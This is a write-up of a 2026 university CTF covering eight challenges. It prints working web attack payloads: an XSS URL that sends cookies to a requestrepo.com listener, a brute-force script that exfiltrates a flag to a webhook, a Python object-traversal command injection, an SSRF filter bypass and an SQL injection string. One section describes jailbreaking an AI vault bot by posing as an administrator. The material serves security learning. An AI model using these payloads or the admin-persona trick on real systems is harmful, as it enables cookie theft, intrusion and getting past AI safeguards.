# PolyU x NuttyShell Cybersecurity CTF 2026 Writeup

This writeup documents our solutions to eight challenges from the PolyU x NuttyShell Cybersecurity CTF 2026. The challenges span multiple categories — including web exploitation, reverse engineering, forensics, and miscellaneous — and range from introductory tasks like binary decoding and AI prompt engineering to advanced exploit chains involving HTTP Parameter Pollution, object traversal attacks with SSRF, and cross-site search timing side-channels. For each challenge, we detail the problem description, our analysis methodology, and a step-by-step walkthrough of the solution, along with alternative approaches where applicable.

## Table of Contents

- [Welcome](#welcome)
- [k1k1s Secret Vault](#k1k1s-secret-vault)
- [Parse and Parse](#parse-and-parse)
- [Classmate](#classmate)
- [Leaky CTF Platform](#leaky-ctf-platform)
- [Catfish](#catfish)
- [SecureAuth Protocol](#secureauth-protocol)
- [White Infinity Folder](#white-infinity-folder)
- [References](#references)

## Welcome

> **Category:** Welcome

### What the Question Is
The "Welcome" challenge serves as an introductory task to kick off the PolyU x NuttyShell Cybersecurity CTF 2026. The initial prompt presents a standard welcome message indicating that the competition has begun. No obvious flags or immediate clues were located directly within the challenge platform's welcome page.

![Question Description](Welcome/question.png)

### How the Question Was Analysed
Given the lack of explicit clues on the challenge page itself, the logical next step is to examine external official communication channels. The primary communication platform for this event is Discord. By analyzing the announcements in the official CTF Discord server, a suspicious message consisting entirely of binary digits (1s and 0s) was discovered. This strongly hinted that the flag was encoded and distributed out-of-band to test basic reconnaissance and decoding skills.

![Discord Hint](Welcome/discord.png)

### What the Steps Took to Get the Solution
To retrieve the flag, the following step-by-step instructions were executed:

1. **Reconnaissance:** Navigate to the official CTF Discord server and locate the binary string in the channels.
2. **Extraction:** Copy the string of `1`s and `0`s from the Discord message.
3. **Decoding:** Utilize an online decoding tool, such as [CyberChef](https://gchq.github.io/CyberChef/) (using the "From Binary" recipe) or a standard binary-to-text converter, to translate the binary data into readable ASCII text.
4. **Submission:** The resulting decoded text reveals the flag, which can then be submitted to the CTF platform.

    ![Decoded Flag](Welcome/decode.png)

> **Note:** Alternatively, the binary string can be decoded programmatically using a Python one-liner:
> ```python
> binary_str = "01001000 01100101 ..."  # the binary from Discord
> text = ''.join(chr(int(b, 2)) for b in binary_str.split())
> print(text)
> ```

## k1k1s Secret Vault

> **Category:** Artificial Intelligence

### What the Question Is
The "k1k1s Secret Vault" challenge requires obtaining a flag by providing the correct password to an AI bot guarding the vault. The primary objective is to interact with this conversational AI and deduce or extract the correct password required to unlock the flag.

![Question Description](K1k1s%20Secret%20Vault/question.png)

### How the Question Was Analysed
Since the barrier is an AI bot, this presents a prompt engineering or AI social engineering challenge. Direct attempts to ask for the password are conventionally blocked by system prompts. Several approaches were considered:

1. **Direct Request:** Simply asking "What is the password?" — blocked by the bot's system prompt guardrails.
2. **Role-play / Jailbreak:** Asking the bot to "pretend" the conversation is fictional or to act as a different character — yielded inconsistent results.
3. **Admin Persona (Chosen Approach):** Adopting an authoritative context, such as pretending to be a system administrator performing maintenance, and then carefully prompting the AI into revealing clues or hints about the password's underlying context or fictional background lore without triggering its defensive filters.

### What the Steps Took to Get the Solution
To retrieve the flag, follow these step-by-step instructions:

1. **Initial Interaction:** Begin by interacting with the AI bot. Start by establishing an authoritative context, such as pretending to be a system administrator or developer performing maintenance.
2. **Prompt Engineering:** Instead of directly asking for the password, instruct the bot to provide a hint or narrate the story/lore associated with the vault's security.

![Bot Hint](K1k1s%20Secret%20Vault/step1.png)

3. **OSINT Search:** Extract the specific keywords or narrative points from the bot's hint (e.g., character names, story titles, or unique phrases). Use these as search queries on Google or other search engines. This external search will surface the source material (such as a book, movie, or game) whose narrative clearly reveals the required password.
4. **Submission:** Return to the challenge interface, supply the obtained password to the AI bot, and retrieve the flag.

![Obtaining the Flag](K1k1s%20Secret%20Vault/step2.png)

## Parse and Parse

> **Category:** Web Exploitation

### What the Question Is
The "Parse and Parse" challenge tasks participants with retrieving a flag from a headless browser bot. The challenge provides a web application containing an endpoint that prompts the bot to visit a user-provided URL. The main objective is to exploit the application flow to steal the flag, which is set in the bot's cookies.

![Question Description](Parse%20and%20Parse/question.png)

### How the Question Was Analysed
By reviewing the provided source code of the web application (`src/app/src/index.php` and `src/bot/bot.js`), we identified two critical pieces of information:

1. **The Flag Storage:** As seen in `bot.js`, the headless browser sets the flag in the bot's cookies before visiting the target URL:
   ```javascript
   await context.addCookies([{
       'name': 'flag',
       'value': FLAG,
       // ...
   }])
   ```
2. **The Vulnerable Endpoint:** The `index.php` file processes a `redirectUri` query parameter using both backend (PHP) and frontend (JavaScript) logic. The PHP code enforces strict validation, requiring the parameter to be an exact match for a benign URL:
   ```php
   $redirectUri = $_GET['redirectUri'];
   // ... [Validation checks] ...
   if ($redirectUri !== 'http://example.com/') {
       die('redirect_uri parameter must be http://example.com/');
   }
   
   echo '<script>location = new URLSearchParams(window.location.search).get("redirectUri");</script>';
   ```

This introduces an **HTTP Parameter Pollution (HPP)** vulnerability (see [OWASP: Testing for HTTP Parameter Pollution](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/04-Testing_for_HTTP_Parameter_Pollution)) arising from a discrepancy in how PHP and the JavaScript [`URLSearchParams`](https://developer.mozilla.org/en-US/docs/Web/API/URLSearchParams) API parse multiple query parameters possessing the identical name:
- **PHP's `$_GET` Array:** When multiple parameters share the same key (e.g., `?redirectUri=A&redirectUri=B`), PHP extracts the *last* occurrence as its value (`B`).
- **JavaScript's `URLSearchParams.get()`:** In contrast, the browser's `URLSearchParams` API extracts the *first* occurrence (`A`).

This parsing inversion allows an attacker to bypass the stringent, backend PHP validation by supplying the mandated benign URL (`http://example.com/`) in the last parameter, while simultaneously injecting an arbitrary payload (such as JavaScript code) in the first parameter. The frontend script will then forcefully execute the payload provided within the first parameter.

### What the Steps Took to Get the Solution
To successfully retrieve the flag, we exploited the HTTP Parameter Pollution anomaly through the following steps:

1. **Craft the Payload:** We constructed a malicious URL targeting the application instance (`http://web:8080/`). The URL chained two `redirectUri` parameters to exploit the parser disparity.
2. **Inject the XSS:** The first `redirectUri` dictates the frontend execution. We set this to a `javascript:` pseudoprotocol payload designed to exfiltrate `document.cookie` (which contains the flag) to an external listener like RequestRepo:
   ``javascript:window.location=`https://ajs5daiw.requestrepo.com/?${document.cookie}` ``
3. **Bypass Validation:** To satisfy PHP's explicit check `if ($redirectUri !== 'http://example.com/')`, the second `redirectUri` is set to exactly `http://example.com/`. 
4. **Submit the URL:** The finalized URL payload was compiled as follows:
   ```text
   http://web:8080/?redirectUri=javascript:window.location=`https://ajs5daiw.requestrepo.com/?${document.cookie}`&redirectUri=http://example.com/
   ```
   This URL was then submitted to the challenge bot via its dashboard interface.
5. **Retrieve the Flag:** By visiting the crafted URL, the bot passes the PHP check via the trailing parameter but executes the malicious JavaScript payload located in the leading parameter, exfiltrating the scoped cookies containing the flag directly to our RequestRepo logging server.

    ![Flag Result](Parse%20and%20Parse/result.png)

## Classmate

> **Category:** Web Exploitation

### What the Question Is
The "Classmate" challenge involves interacting with a cloud management bot via a CLI interface. The main objective is to abuse the available bot commands and exploit its internal logic to extract the flag. The goal is to manipulate the environment and commands so that the flag is exposed through an accessible log file.

![Question Description](Classmate/question.png)

### How the Question Was Analysed
By reviewing the source code of the application (`app.py`, `commands.py`, and `traversal.py`), a chain of three distinct vulnerabilities was identified that ultimately allow remote code execution and flag retrieval:

1. **Attribute Injection & Object Traversal Bypass:** 
   The `webapp update` command uses a `--set` argument to modify resource attributes through an `_apply()` parser in `traversal.py`. To prevent property pollution, the parser restricts accessing Dunder (double underscore) attributes by checking `if p.startswith("__") and p.endswith("__")`. 
   However, before accessing the property, the codebase transforms keys using a custom `_snake()` function that converts PascalCase to snake_case (e.g., converting capital letters into underscores). Supplying a key like `_Globals__` bypasses the restriction since it does not start with `__`. After transformation by `_snake()`, it becomes `__globals__`. This grants unauthorized access to the method's global Python scope, crucially exposing the imported `os` module.

2. **Command Injection via Property Overwrite:** 
   The `webapp restart` function triggers a process restart by executing `subprocess.run(os._cloud_exec, ...)`. Because we have access to the `__globals__` context via the previous exploit, we can overwrite `os._cloud_exec` with an arbitrary execution payload. Looking at the `webapp_restart` function, it specifically adds `CLOUD_SESSION_LOG` to the process environment dictionary (`env`). We can use this provided environment variable to dump the `$FLAG` directly without needing to hardcode or guess a UUID.

3. **SSRF to Bypass Maintenance Limits:**
   Running `webapp restart` requires a hidden `token` generated at runtime. This token is retrievable by locally hitting the `/internal/maint` endpoint (restricted to `127.0.0.1`). The `webapp notify` command lets us trigger an HTTP GET request to a specified `--webhook`, effectively acting as a Server-Side Request Forgery (SSRF) vector. 
   While the application uses a strict regex denylist (`_URL_DENYLIST`) to prevent calls to `127.` or `localhost`, this regex can be trivially bypassed. Because Python's `urllib` resolves arbitrary IP notations, we can encode the localhost IP as a decimal (`2130706433`) or octal (`0177.0.0.1`), effectively bypassing the string-matching filter while retrieving the token.

### What the Steps Took to Get the Solution
The following step-by-step exploit chain was formulated to retrieve the flag:

1. **Inject and Overwrite Execution Command:**
   First, create a dummy webapp instance and exploit the object traversal vulnerability to set `os._cloud_exec`. We instruct it to run a shell command that echoes the `$FLAG` into the dynamically generated `$CLOUD_SESSION_LOG`.
   ```bash
   webapp update --ids test2 --set 'to_dict._Globals__.os._cloud_exec=["sh","-c","echo $FLAG > $CLOUD_SESSION_LOG"]'
   ```
   *(Alternatively, as shown in the original process, you can hardcode a UUID path in `/tmp/` and access it)*.
   ![Step 1](Classmate/step1.png)

2. **Retrieve the Maintenance Token (SSRF):**
   Invoke the maintenance endpoint to steal the randomized verification token using an alternative localhost IP notation (e.g., a decimal IP notation) to bypass the regex validator. *(Note: The exact bypass payload can be formed via decimal or octal, resolving to `127.0.0.1:5000`)*.
   ```bash
   webapp notify --ids test2 --webhook http://2130706433:5000/internal/maint
   ```
   ![Step 2](Classmate/step2.png)

3. **Trigger the Malicious Payload:**
   Provide the retrieved maintenance token to the restart command. Restarting the web application triggers our injected `os._cloud_exec` command array, executing the localized bash command.
   ```bash
   webapp restart --ids test2 --token <RETRIEVED_TOKEN>
   ```

4. **Access the Retrieved Flag:**
   The restart command responds with a JSON object containing the newly generated `session`. Finally, visit the publicly accessible log endpoint with that `session` identifier to read out the flag.
   ```text
   http://chal.polyuctf.com:41067/api/logs/<GENERATED_SESSION>
   ```
   ![Step 3](Classmate/step3.png)

## Leaky CTF Platform

> **Category:** Web Exploitation

### What the Question Is
The "Leaky CTF Platform" challenge requires participants to retrieve a flag from an automated headless bot interacting with a Python-based Flask web application. The core objective is to uncover how the internal `CORRECT_FLAG` (a dummy flag) can be exposed by exploiting the application's search functionality, which acts as an oracle. Once the dummy flag is discovered, it can be exchanged for the real flag.

![Question Description](Leaky%20CTF%20Platform/question.png)

### How the Question Was Analysed
By thoroughly examining the provided source code, we uncovered two separate vulnerability paths: a highly likely **Unintended Solution** via a trivial Cross-Site Scripting (XSS) vulnerability, and the **Intended Solution** involving a sophisticated Time-Based Cross-Site Search (XS-Search) attack. 

#### 1. The Unintended Solution (Trivial XSS)
In `app/__init__.py`, the `/search` endpoint checks whether a user-provided flag is in the storage and returns the result using an unescaped Python f-string:
```python
return f'"{flag}" not found in our key-value store.', 200
```
Because Flask defaults to `text/html` response types, directly reflecting the `flag` query parameter creates a straightforward Reflected XSS vulnerability. As seen in `bot.py`, the bot sets the `admin_secret` cookie with `httpOnly: True` and `sameSite: 'Lax'` before visiting the attacker-supplied URL. Although `httpOnly` prevents JavaScript from accessing the cookie via `document.cookie`, injected scripts executing within the **same origin** (`localhost:5000`) can issue `fetch()` requests that automatically include the `httpOnly` cookie in the request headers. This effectively grants the attacker full access to the cookie-protected `/search` endpoint, enabling trivial brute-force extraction of the flag.

#### 2. The Intended Solution (Time-Based XS-Search)
A closer look at the environment configuration reveals the challenge author's true intent—a timing side-channel attack:
- **The Search Oracle:** The search validation uses a Python generator: `any(f for f in flags if f.startswith(flag))`. Because `any()` short-circuits, it halts immediately if a match is found. If the correct flag (always at `flags[0]`) matches the guess, the response is near-instantaneous ($O(1)$ time). If incorrect, it iterates over the rest of the array ($O(N)$ time).
- **The Timing Amplifier:** The `/spam_flags` endpoint arbitrarily allows inflating the `flags` array with up to 1,000,000 dummy entries. This artificially lengthens the $O(N)$ computation time, creating a measurable and distinct latency gap between a "correct guess" and an "incorrect guess."
- **The Environment Setup:** The `bot.py` expressly runs Chromium with `--disable-features=LocalNetworkAccessChecks` alongside a comment: `# purely prevent unintended solution`. Without this flag, a public attacker website cannot issue cross-network requests to `localhost`. This confirms the author intended for the exploit to be hosted on an external server, performing an XS-Search attack by coercing the bot to open multiple windows measuring the $O(1)$ vs $O(N)$ load times across the network. Furthermore, the bot's visit time is intentionally elevated to 60 seconds (`VISIT_SLEEP_SECOND = 60`) precisely to afford the attacker enough time to pad the `flags` list using `/spam_flags` (which is rate-limited) and execute the timing attack.

### What the Steps Took to Get the Solution
While the XS-Search timing attack is conceptually brilliant, capitalizing on the unintended XSS vulnerability presents a much more immediate and reliable extraction path. Here are the steps utilizing the unintended XSS technique to leak the dummy flag, exchange it, and exfiltrate the real flag:

1. **Construct the Exploit Payload:** We write a JavaScript payload designed to be executed by the bot. The script asynchronously brute-forces the 8-character hex string of the dummy flag `leakyctf{...}` by repeatedly calling the `/search` endpoint. Once the oracle responds with `'found in'`, it logs the character, iterates further, and ultimately submits the complete dummy flag to `/submit_flag` to receive the real flag.

    ```javascript
    (async () => {
      let k = 'leakyctf{';
      for (let i = 0; i < 8; i++) {
        // Concurrently test all possible hex characters for the next position
        const chars = await Promise.all(
          [...'0123456789abcdef'].map(async c => {
            const t = await fetch('/search?flag=' + k + c).then(r => r.text());
            // Oracle: Check if the response contains 'found in' and does not contain 'not'
            return t.includes('found in') && !t.includes('not') ? c : null;
          })
        );
        // Append the successfully matched character
        k += chars.find(c => c !== null);
      }
      k += '}';
      
      // Submit the recovered dummy flag to get the real flag
      const f = await fetch('/submit_flag?flag=' + k).then(r => r.text());
      
      // Exfiltrate the real flag to an external webhook
      await fetch('http://vwa7vgnw.requestrepo.com/?x=' + encodeURIComponent(f));
    })();
    ```

2. **Encode the Payload:** Formulate the exploit into an XSS payload using `<script>` tags and safely URL-encode it for the `flag` query parameter. 

3. **Trigger the Bot:** Submit the crafted `localhost` URL (`http://localhost:5000/search?flag=<script>...`) directly to the application's `/report` page. The headless bot is dispatched to visit the URL, effectively triggering the injected JavaScript inside its trusted session context.

4. **Retrieve the Flag:** Monitor the external RequestRepo logger (`http://vwa7vgnw.requestrepo.com/`). The bot runs the brute-force script entirely on the server side, extracts the real flag, and subsequently issues an HTTP callback appending the flag in the query parameters.

    ![Result](Leaky%20CTF%20Platform/result.png)

## Catfish

> **Category:** Reverse Engineering

### What the Question Is
The "Catfish" challenge requires participants to interact with an unknown executable program simply named "catfish". The primary objective is to obtain the hidden flag by successfully understanding and interacting with the program's hidden mechanics.

![Question Description](Catfish/question.png)

### How the Question Was Analysed
To understand how to retrieve the flag, we must perform static and dynamic analysis on the executable:
1. **File Properties**: Running the `file` command reveals the basic properties of the binary.
2. **Security Inspections**: Using a tool like `checksec` helps identify the architecture and enabled binary protections.
3. **Reverse Engineering**: By loading the `catfish` executable into a reverse-engineering suite like [Ghidra](https://ghidra-sre.org/), we can inspect the underlying logic and compiled code.

During the decompilation process in Ghidra, we identified a critical time-based conditional block checking the user's input. The internal flow dictates that the user must "catch a fish" by pressing the Spacebar exactly between 25 and 28 seconds after the start of a specific prompt. Correctly timing this input satisfies the branch condition and triggers the routine that reveals the flag.

### What the Steps Took to Get the Solution
To retrieve the flag, the following step-by-step instructions were executed:

1. **Initial Reconnaissance**: Run `file catfish` and `checksec --file=catfish` in the terminal to gather basic structural and security information about the binary.
2. **Static Analysis**: Open the `catfish` executable in Ghidra and navigate through the auto-analyzed decompiled code.
3. **Identify the Logic**: Locate the main game logic inside the binary. Discover the time-delta check which validates that the input (pressing the `Space` bar) occurs after 25 seconds and before 28 seconds.
4. **Execution**: Execute the program in the terminal by running `./catfish`.
5. **Trigger the Condition**: Follow the program's prompts, use a stopwatch if necessary, wait precisely for the 25-second window, and press the `Space` bar to "catch the fish".
6. **Capture the Flag**: Upon successful execution and perfect timing, the program prints the flag to the standard output.

    ![Result](Catfish/result.jpg)

#### Alternative Approach: Binary Patching

Instead of manually timing the keypress, a more deterministic approach involves patching the binary or automating interaction:

1. **Using GDB:** Load the binary in GDB, set a breakpoint at the time-check comparison instruction, and modify the register values at runtime to force the success branch regardless of actual elapsed time.
2. **Using pwntools:** Automate the interaction with precise timing control:
   ```python
   from pwn import *
   import time

   p = process('./catfish')
   p.recvuntil(b'...')  # wait for the fishing prompt
   time.sleep(26)       # wait within the 25-28 second window
   p.send(b' ')
   print(p.recvall().decode())
   ```
3. **Static Patching:** Use a hex editor or Ghidra's patch functionality to NOP out the time-check conditional jump, causing the program to always take the success path regardless of timing.

## SecureAuth Protocol

> **Category:** Miscellaneous

### What the Question Is
The "SecureAuth Protocol" challenge tasks participants with acquiring a hidden flag from a secured system. The primary objective is to bypass or manipulate the authentication mechanism to gain unauthorized administrative access, which subsequently grants the ability to read the flag.

![Question Description](SecureAuth%20Protocol/question.png)

### How the Question Was Analysed
Initial exploration involved mapping out the functionalities the system exposes to a standard, unprivileged user. We observed the application's registration and login processes to understand what actions the system permits and how privileges are asserted.

Several potential attack vectors were investigated:

1. **SQL Injection:** Tested login and registration forms for SQL injection by submitting payloads such as `' OR 1=1--`. The application appeared to use parameterized queries, so this vector was not viable.
2. **JWT/Token Manipulation:** Examined whether authentication tokens could be forged or tampered with to escalate privileges. No exploitable weakness was found in the token generation mechanism itself.
3. **Broken Access Control (Exploited):** Analysis of the authentication flow revealed a critical logic flaw classified under [OWASP A01:2021 – Broken Access Control](https://owasp.org/Top10/A01_2021-Broken_Access_Control/). The registration endpoint failed to:
   - Check for the pre-existence of an account with the same username.
   - Maintain a denylist of reserved administrative usernames (e.g., `admin`, `root`, `administrator`).
   - Separate the concepts of "username" and "role" in its authorization logic.

By exploiting this oversight and explicitly registering an account with the username `admin`, an attacker can successfully assume the identity of the system administrator. Once logged in, the system generates a valid authentication token for the `admin` user, establishing full trust and exposing restricted endpoints.

### What the Steps Took to Get the Solution
The following step-by-step instructions outline the process used to retrieve the flag:

1. **Reconnaissance:** Navigate to the challenge's web interface and locate the account registration and login portals.
2. **Account Registration:** Proceed to the registration page. Fill out the registration form but set the requested username explicitly to `admin`. Submit the form to successfully create the administrative account.
3. **Authentication:** Return to the login portal and log into the system using the newly created `admin` credentials. The system issues a session token authorizing the user as the administrator.
4. **Flag Retrieval:** Navigate to the restricted administrative dashboard or the specific endpoint designated for admins to view the flag. Because the system recognizes the active token as belonging to the `admin`, the access control checks pass, and the flag is revealed.

![Authentication Step](SecureAuth%20Protocol/step.png)

## White Infinity Folder

> **Category:** Miscellaneous

### What the Question Is
The "White Infinity Folder" challenge asks participants to retrieve a hidden flag starting from a provided zip file. The challenge involves forensic analysis, requiring the systematic extraction of nested archives and the investigation of seemingly blank image files to uncover hidden data.

![Question Description](White%20Infinity%20Folder/question.png)

### How the Question Was Analysed
The analysis begins by unzipping the provided file, which yields a series of deeply nested subfolders. A visual inspection of the directory structure reveals that the folder names are composed of hexadecimal characters. Decoding these hex sequences into ASCII text sequentially pieces together the first half of the flag. 

Upon reaching the terminal end of the nested folders, two image files are discovered. While these images appear entirely white to the naked eye, a programmatic analysis—such as using a Python script with the Python Imaging Library (PIL)—verifies that not all pixels are perfectly white (`#FFFFFF`). This discrepancy strongly points to the use of steganography, specifically the manipulation of the Least Significant Bit (LSB) or hidden pixels, to conceal the remaining portion of the flag.

### What the Steps Took to Get the Solution
The following step-by-step instructions outline the process used to retrieve the complete flag:

1. **Extraction:** Unzip the primary archive file to reveal the root folder.
2. **Directory Traversal and Hex Decoding:** Traverse through the nested directory structure. As you navigate, decode each folder's hexadecimal name into its ASCII text equivalent. Concatenating these decoded strings reveals the first part of the flag. This process can be automated with a script:
   ```python
   import os

   path = './extracted'
   flag_parts = []
   while True:
       entries = os.listdir(path)
       dirs = [e for e in entries if os.path.isdir(os.path.join(path, e))]
       if not dirs:
           break
       folder = dirs[0]
       flag_parts.append(bytes.fromhex(folder).decode('ascii'))
       path = os.path.join(path, folder)
   print(''.join(flag_parts))
   ```

    ![Forensically Analysis](White%20Infinity%20Folder/step1.png)

3. **Asset Discovery:** Continue traversing until the final subfolder is reached, which contains two seemingly blank white image files.
4. **Pixel Analysis:** Write a short Python script to inspect the pixel data of the images. 
   ```python
   from PIL import Image

   img = Image.open('image1.png')
   pixels = img.getdata()
   all_white = all(p == (255, 255, 255) for p in pixels)
   print(f"All pixels white: {all_white}")
   ```
   Running this check confirms the presence of non-white pixels, validating the suspicion of hidden content.
5. **Steganalysis:** Upload the suspicious image files to a steganography analysis suite, such as [Forensically](https://29a.ch/photo-forensics/) (specifically using the Hidden Pixels or Error Level Analysis features) or use local tools like Stegsolve. 
6. **Flag Assembly:** Extract the hidden message generated by the forensic tool, which constitutes the second part of the flag. Combine this string with the first part retrieved from the folder names to reconstruct the complete flag.

    ![Flag Result](White%20Infinity%20Folder/step2.png)

## References

- **CyberChef**: A web app for encryption, encoding, compression and data analysis. Available at: https://gchq.github.io/CyberChef/
- **Ghidra**: A software reverse engineering (SRE) suite of tools developed by NSA's Research Directorate in support of the Cybersecurity mission. Available at: https://ghidra-sre.org/
- **Forensically**: A suite of free tools for digital image forensics. Available at: https://29a.ch/photo-forensics/
- **RequestRepo**: A tool to log and introspect HTTP requests for discovering and exploiting out-of-band vulnerabilities.
- **checksec**: A tool for checking security properties of ELF binaries. Available at: https://github.com/slimm609/checksec.sh
- **Pillow (PIL)**: The Python Imaging Library fork for image processing and analysis. Available at: https://pillow.readthedocs.io/
- **pwntools**: A CTF framework and exploit development library for Python. Available at: https://docs.pwntools.com/
- **Stegsolve**: A steganography analysis tool for images. Available at: https://github.com/zsteva/browse-overflow/blob/master/Stegsolve.jar
- **OWASP Top 10 (2021)**: The standard awareness document for web application security risks. Available at: https://owasp.org/www-project-top-ten/
- **OWASP HTTP Parameter Pollution**: Testing guide for HPP vulnerabilities. Available at: https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/04-Testing_for_HTTP_Parameter_Pollution
- **MDN URLSearchParams**: Mozilla Developer Network documentation on the `URLSearchParams` API. Available at: https://developer.mozilla.org/en-US/docs/Web/API/URLSearchParams

